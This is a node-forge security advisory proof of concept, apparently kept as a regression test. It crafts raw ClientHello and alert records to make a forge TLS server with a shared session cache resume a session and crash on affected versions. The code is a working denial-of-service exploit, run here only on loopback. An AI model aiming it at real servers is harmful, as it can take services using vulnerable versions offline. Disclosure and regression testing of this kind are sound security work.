// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-7748-3pxh-4r6r
//
// @iamatownboy
//
// Regression tests: tests/unit/tls.js ("session cache").
//
// Run: node tests/pocs/ghsa-7748-3pxh-4r6r.js
// Uses loopback sockets on 127.0.0.1.

// PoC (node-forge TLS session cache). Run from the root of a node-forge checkout:
//   node poc.js
// Starts a forge TLS server on 127.0.0.1 that shares one session cache across connections,
// then opens two connections. On affected versions the process exits with an uncaught TypeError.
const net = require('net');
const forge = require('../..');

const keys = forge.pki.rsa.generateKeyPair(1024);
const cert = forge.pki.createCertificate();
cert.publicKey = keys.publicKey;
cert.serialNumber = '01';
cert.validity.notBefore = new Date();
cert.validity.notAfter = new Date(Date.now() + 86400000);
cert.setSubject([{name: 'commonName', value: 'server'}]);
cert.setIssuer([{name: 'commonName', value: 'server'}]);
cert.sign(keys.privateKey);
const certPem = forge.pki.certificateToPem(cert);
const keyPem = forge.pki.privateKeyToPem(keys.privateKey);

// one session cache shared by all connections (needed for resumption across connections)
const sessionCache = forge.tls.createSessionCache();

const server = net.createServer(socket => {
  const conn = forge.tls.createConnection({
    server: true,
    sessionCache,
    getCertificate: () => certPem,
    getPrivateKey: () => keyPem,
    tlsDataReady: c => socket.write(c.tlsData.getBytes(), 'binary'),
    dataReady: c => c.data.getBytes(),
    closed: () => socket.end(),
    error: () => socket.destroy()
  });
  socket.on('data', data => conn.process(data.toString('binary')));
  socket.on('error', () => {});
});

// Raw ClientHello bytes. With sid, a client cache that holds sid makes forge put sid into the hello.
function clientHello(sid) {
  let out = '';
  const cache = sid ? forge.tls.createSessionCache() : null;
  if(sid) cache.setSession(sid, {id: sid, version: forge.tls.Version, sp: {}});
  forge.tls.createConnection({
    server: false, sessionCache: cache, verify: () => true,
    tlsDataReady: c => { out += c.tlsData.getBytes(); },
    dataReady() {}, closed() {}, error() {}
  }).handshake(sid);
  return out;
}
function send(port, bytes) {
  return new Promise(resolve => {
    let got = '';
    const s = net.connect(port, '127.0.0.1', () => s.write(bytes, 'binary'));
    s.on('data', d => { got += d.toString('binary'); });
    s.on('close', () => resolve(got));
    s.on('error', () => resolve(got));
    setTimeout(() => s.destroy(), 1000);
  });
}

server.listen(0, '127.0.0.1', async () => {
  const port = server.address().port;
  // connection 1: ClientHello followed by a close_notify alert record (15 03 01 00 02 01 00)
  const reply = forge.util.createBuffer(await send(port, clientHello() + '\x15\x03\x01\x00\x02\x01\x00'));
  reply.getBytes(5 + 4 + 2 + 32); // record header, handshake header, version, random
  const sid = reply.getBytes(reply.getByte());
  console.log('connection 1: session ID from ServerHello =', forge.util.bytesToHex(sid));
  // connection 2: ClientHello that asks to resume that session ID
  await send(port, clientHello(sid));
  console.log('connection 2 handled; the server process is still running (not affected)');
  process.exit(0);
});
